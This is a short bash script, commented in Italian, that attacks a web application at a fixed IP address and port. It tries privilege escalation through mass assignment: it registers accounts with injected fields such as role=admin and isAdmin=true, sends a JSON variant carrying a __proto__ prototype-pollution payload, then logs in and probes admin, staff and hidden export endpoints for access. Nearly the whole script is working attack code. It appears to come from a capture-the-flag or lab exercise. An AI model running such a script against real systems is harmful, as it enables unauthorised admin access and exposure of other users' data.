#!/bin/bash
# Prova privilege-escalation via mass-assignment alla registrazione (urlencoded e JSON),
# poi verifica se cambia qualcosa (export popolati, pagine staff, ticket altrui).
B="${B:-http://154.57.164.78:39263}"
U="mass$RANDOM"
P="Passw0rd!123"
C="cj_$U.txt"

echo "[*] Registro ${U} con campi extra di privilegio (urlencoded)..."
curl -s -o /dev/null -c "$C" "$B/register" \
  --data-urlencode "username=${U}" \
  --data-urlencode "password=${P}" \
  --data-urlencode "account=Pine Street Cafe" \
  --data-urlencode "role=admin" \
  --data-urlencode "isAdmin=true" \
  --data-urlencode "admin=true" \
  --data-urlencode "staff=true" \
  --data-urlencode "isStaff=true" \
  --data-urlencode "type=admin" \
  --data-urlencode "group=staff"

echo "[*] Login..."
curl -s -o /dev/null -c "$C" -b "$C" "$B/login" \
  --data-urlencode "username=${U}" --data-urlencode "password=${P}"

echo "[*] Esito post-login:"
echo -n "   /support  : "; curl -s -o /dev/null -w "%{http_code}\n" -b "$C" "$B/support"
echo -n "   openapi   : "; curl -s -b "$C" "$B/.well-known/qa/07b2141270/openapi.json"; echo
echo -n "   inventory : "; curl -s -b "$C" "$B/staging/bddee8fe06/inventory.json"; echo
echo "   pagine staff/admin:"
for p in /admin /staff /agent /review /queue /internal /exports /audit /qa; do
  printf "     %-10s " "$p"; curl -s -o /dev/null -w "%{http_code}\n" -b "$C" "$B$p"
done

echo
echo "[*] Variante JSON (se l'app accetta application/json):"
U2="massj$RANDOM"; C2="cj_$U2.txt"
curl -s -i "$B/register" -H "Content-Type: application/json" \
  -d "{\"username\":\"$U2\",\"password\":\"$P\",\"account\":\"X\",\"role\":\"admin\",\"isAdmin\":true,\"__proto__\":{\"isAdmin\":true}}" \
  | head -5
echo "[i] Guarda se un export smette di dire 'export pending' o se una pagina staff da' 200."
